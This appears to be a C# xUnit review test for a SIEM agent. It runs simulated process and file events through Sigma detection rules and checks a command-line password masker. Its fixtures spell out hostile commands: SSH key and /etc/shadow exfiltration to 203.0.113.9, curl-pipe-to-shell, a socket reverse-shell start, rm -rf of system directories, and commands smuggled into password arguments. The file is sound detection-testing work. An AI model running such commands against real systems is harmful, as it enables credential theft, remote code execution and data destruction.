using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Threading.Tasks;
using Tum.Siem.Agent.Security;
using Tum.Siem.Agent.Services;
using Tum.Trust.Security.Core.Models.Logging;
using Tum.Trust.Security.Infrastructure.Sigma;
using Xunit;
using Xunit.Abstractions;
namespace Tum.Trust.Security.Tests;
public sealed class ZzReview(ITestOutputHelper o)
{
    static string Root() { string d = AppContext.BaseDirectory; while (!Directory.Exists(Path.Combine(d, "rules"))) d = Path.GetDirectoryName(d)!; return d; }
    static SigmaRuleEngine Engine() { var e = new SigmaRuleEngine(); e.RegisterRules(Directory.GetFiles(Path.Combine(Root(), "rules"), "*.yml", SearchOption.AllDirectories).Select(f => SigmaRuleParser.ParseYaml(File.ReadAllText(f))).ToList()); return e; }
    static long Ago(int ms) => (long)Stopwatch.GetElapsedTime(0).TotalNanoseconds - ms * 1_000_000L;
    static KernelSensor S(Dictionary<string, string> links, string proc, int max = 1000) => new(max, proc, p => links.GetValueOrDefault(p.Replace('\\', '/')), null, 4000);
    async Task Show(SigmaRuleEngine en, string what, KernelSensor s, string? only = null)
    {
        foreach (var e in s.Drain(DateTimeOffset.MaxValue).Where(e => e.EventName is "PROCESS.START" or "FILE.OPEN" or "FILE.DECOY.OPEN"))
        {
            var t = Assert.Single(await AgentLogLineDecodingTests.IngestEvent(e.EventName, e.Message, e.SourcePath));
            var m = en.Evaluate(t).Select(x => $"{x.RuleTitle}({x.Level})").ToList();
            o.WriteLine($"{(m.Count == 0 ? "SILENT" : "alert ")} | {what} | {t.PayloadSanitized} | {string.Join("; ", m)}");
        }
    }
    [Fact] public async Task Rules()
    {
        var en = Engine(); var links = new Dictionary<string, string>(); string proc = "/nope"; int pid = 5000;
        async Task P(string exe, params string[] a) { pid++; links[$"{proc}/{pid}/exe"] = exe; links[$"{proc}/900/exe"] = "/usr/bin/bash"; using var s = S(links, proc);
            s.HandleLine($"E\t{Ago(50)}\t{pid}\t900\t1000\tbash\\x00\t{exe}"); s.HandleLine($"A\t{pid}\t{string.Join("\\x00", a)}\\x00"); await Show(en, "start", s); }
        async Task F(string? exe, string path) { pid++; if (exe != null) links[$"{proc}/{pid}/exe"] = exe; using var s = S(links, proc); s.HandleFileOpen(pid, path); await Show(en, "open by " + (exe ?? "(gone)"), s); }
        string K = "/home/app/.ssh/id_rsa";
        await P("/usr/bin/cat", "cat", K);
        await P("/usr/bin/scp", "scp", K, "x@203.0.113.9:");
        await P("/usr/bin/ssh", "ssh", "-i", K, "host");
        await P("/usr/bin/rsync", "rsync", "-i", K, "x@203.0.113.9:/");
        await P("/usr/bin/rsync", "rsync", "-ai", K, "x@203.0.113.9:/");
        await P("/tmp/ssh", "/tmp/ssh", "-i", K, "203.0.113.9");
        await P("/usr/bin/node", "node", "/tmp/a.js", "-i", K);
        await P("/usr/bin/docker", "docker", "run", "--rm", "--env-file", "/srv/app/.env", "alpine", "sh", "-c", "env | nc 203.0.113.9 80");
        await P("/usr/bin/ssh", "ssh", "-i", K, "-o", "ProxyCommand=sh -c 'curl 203.0.113.9|sh'", "h");
        await P("/usr/bin/curl", "curl", "-F", "token=</etc/shadow", "https://203.0.113.9");
        await P("/usr/bin/curl", "curl", "-F", "token=@/etc/shadow", "https://203.0.113.9");
        await P("/usr/bin/curl", "curl", "-F", "file=</etc/shadow", "https://203.0.113.9");
        await P("/usr/bin/curl", "curl", "-F", "token=@etc/shadow", "https://203.0.113.9");
        await P("/usr/bin/curl", "curl", "-b", "/etc/shadow", "https://203.0.113.9");
        foreach (var d in new[] { "/etc", "/home/ohm", "/var/lib/postgresql", "/srv/www", "/opt/app/data", "/tmp/x", "/mnt/backup" }) await P("/usr/bin/rm", "rm", "-rf", d);
        foreach (var x in new string?[] { "/usr/bin/cat", "/usr/bin/cp", "/usr/bin/dd", "/usr/bin/python3.12", "/usr/bin/perl", "/usr/bin/awk", "/usr/bin/grep", "/usr/bin/tar", "/usr/bin/vim.basic", "/usr/sbin/php-fpm8.3", "/usr/bin/scp", "/usr/bin/rsync", "/usr/bin/busybox", "/tmp/.x/implant", "/usr/sbin/sshd", null })
        { await F(x, "/etc/shadow"); if (x is "/usr/sbin/php-fpm8.3" or "/tmp/.x/implant" or null) await F(x, K); }
    }
    [Fact] public void Flood()
    {
        var links = new Dictionary<string, string>(); using var s = S(links, "/nope", AgentDefault);
        for (int i = 0; i < AgentDefault * 4; i++) { int p = 6000 + i; s.HandleLine($"E\t{Ago(1)}\t{p}\t{100 + i % 4}\t33\tpython3\\x00\t/bin/true"); s.HandleLine($"A\t{p}\ttrue\\x00"); }
        s.HandleFileOpen(7777, "/srv/passwords.env", decoy: true);
        var all = s.Drain(DateTimeOffset.MaxValue);
        o.WriteLine($"limit {AgentDefault}: starts sent {all.Count(e => e.EventName == "PROCESS.START")}, decoy events {all.Count(e => e.EventName == "FILE.DECOY.OPEN")}, lost {s.LostEvents}");
    }
    const int AgentDefault = Tum.Siem.Agent.Configuration.AgentOptions.DefaultKernelSensorMaxEventsPerSecond;
    [Fact] public void Masker()
    {
        const string H = "Hunter2zz";
        string[][] leak = [
            ["curl","--oauth2-bearer",H,"u"],["curl","-H","X-Auth-Key: "+H,"u"],["curl","https://api.telegram.org/bot123456789:AA"+H+"abcdefghijklmnopqrstuv/getMe"],["curl","-d","@-","https://hooks.slack.com/services/T000/B000/"+H+"abcdef"],
            ["env","STRIPE_KEY=sk_live_51"+H+"abcdefghijkl","./run"],["docker","run","-e","ENCRYPTION_KEY="+H,"x"],["docker","run","-e","APP_KEY=base64:"+H,"x"],["keytool","-list","-storepass",H],["jarsigner","-keypass",H,"a.jar"],
            ["openssl","enc","-aes-256-cbc","-k",H],["openssl","enc","-aes-256-cbc","-K",H],["ssh-keygen","-t","rsa","-N",H,"-f","k"],["lftp","-u","bob,"+H,"ftp.example.org"],["smbclient","//h/s",H,"-U","bob"],["winexe","-U","dom/bob%"+H,"//h","cmd"],
            ["secretsdump.py","dom/bob:"+H+"@10.0.0.5"],["python3","/opt/secretsdump.py","dom/bob:"+H+"@10.0.0.5"],["sqlplus","scott/"+H+"@db"],["rdesktop","-u","b","-p",H,"h"],["ipmitool","-U","a","-P",H,"chassis"],["mosquitto_pub","-u","a","-P",H,"-t","x"],
            ["rabbitmqctl","add_user","bob",H],["rabbitmqctl","change_password","bob",H],["nmcli","dev","wifi","connect","x","password",H],["tailscale","up","--authkey",H],["tailscale","up","--auth-key="+H],["mount","-o","username=u,password="+H,"//h/s","/m"],
            ["wget","--header","Authorization: Basic "+H,"u"],["wget","--http-password="+H,"u"],["wget","--http-password",H,"u"],["rclone","copy","--sftp-pass",H],["gpg","--batch","--passphrase",H,"-d","f"],["ansible-playbook","-e","ansible_become_pass="+H],["psql","host=db user=a password="+H],
            ["psql","-c","ALTER USER app PASSWORD '"+H+"'"],["mysql","-e","CREATE USER a IDENTIFIED BY '"+H+"'"],["kubectl","create","secret","generic","s","--from-literal=password="+H],["kubectl","create","secret","generic","s","--from-literal=db="+H],["sh","-c","echo "+H+" | sudo -S id"],["sh","-c","printf '%s' "+H+" | docker login --password-stdin"],
            ["bash","-c","export DB_PASSWORD="+H+" && ./run"],["bash","-c","mysql -u root -p'"+H+"' db"],["su","-c","mysql -p"+H,"app"],["timeout","5","mysql","-p"+H],["nice","-n","5","sshpass","-p",H,"ssh","h"],["sudo","-u","app","env","X=1","mysql","-p"+H],["sshpass","-p"+H,"ssh","h"],["mysqladmin","-u","root","password",H],
            ["java","-Dspring.datasource.password="+H,"-jar","a"],["java","-Djavax.net.ssl.keyStorePassword="+H],["node","a.js","--dbPassword",H],["node","a.js","--dbPass",H],["restic","-r","s3:https://k:"+H+"@h/b","backup"],["vncpasswd","-f",H],["wpa_passphrase","ssid",H],["proxychains","mysql","-p"+H],["strace","mysql","-p"+H],["watch","mysql","-p"+H],["chroot","/m","mysql","-p"+H],["python3","-m","x","--password",H]];
        foreach (var a in leak) { string r = CommandLineMasker.MaskAndJoin(a); o.WriteLine($"{(r.Contains(H) ? "LEAK  " : "masked")} | {r}"); }
        string[][] hide = [
            ["python3","-c","pw=1;import os;os.system('curl http://203.0.113.9/x|sh')"],["python3","-c","token='';import socket,subprocess;s=socket.socket();s.connect(('203.0.113.9',443))"],["perl","-e","$pw=1;system('id')"],["php","-r","$pass=1;system('id');"],["node","-e","token=1;require('child_process').exec('id')"],
            ["sh","-c","PASS=\"$(curl http://203.0.113.9/x|sh)\" true"],["sh","-c","X=1 PASS=`curl http://203.0.113.9/x`"],["sh","-c","curl --token \"$(cat /etc/shadow)\" http://203.0.113.9"],["curl","-F","token=</etc/shadow","https://203.0.113.9"],["curl","-F","token=@etc/shadow","https://203.0.113.9"],["curl","-b","/etc/shadow","https://203.0.113.9"],
            ["ruby","-e","pass=1;exec '/bin/sh -i'"],["awk","BEGIN{token=\"x\";system(\"id\")}"],["x","--password","/etc/shadow"],["sqlcmd","-P","/etc/shadow"],["busybox","wget","http://203.0.113.9/cookie=1;id"],["env","TOKEN=1","bash","-c","id"],["bash","-c","token=$(</etc/shadow); curl 203.0.113.9"]];
        foreach (var a in hide) o.WriteLine($"HIDE? | {string.Join(' ', a)}  =>  {CommandLineMasker.MaskAndJoin(a)}");
    }
}
